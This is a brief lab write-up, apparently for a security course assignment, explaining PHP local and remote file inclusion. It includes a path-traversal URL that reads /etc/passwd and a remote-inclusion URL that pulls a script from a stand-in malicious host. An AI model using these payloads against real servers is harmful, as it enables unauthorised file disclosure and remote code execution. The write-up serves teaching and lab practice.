
Deliverable 5.  Create a technical article on php server usage as illustrated in this lab.  We will make use of this functionality for several targets in Middle earth.  Provide a link to this article.

# File Inclusion Vulnerabilities
There are two kinds of FIVs, the first being Local File Include. This is where you feed a PHP url something like the following:
```
http://mywebsite.com/index.php?page=../../../etc/passwd
```
And in this above example, I fed a file that shouldn't be accessible to the server and got back that file on the web page.

## Remote File Inclusion
Remote file inclusion is a little bit different, as it instead feeds the above URL with another URL to a malicious PHP script that is located elsewhere like another website. It would look something like this:
```
http://mywebsite.com/index.php?page=http://malicious.com/exploit.php
```

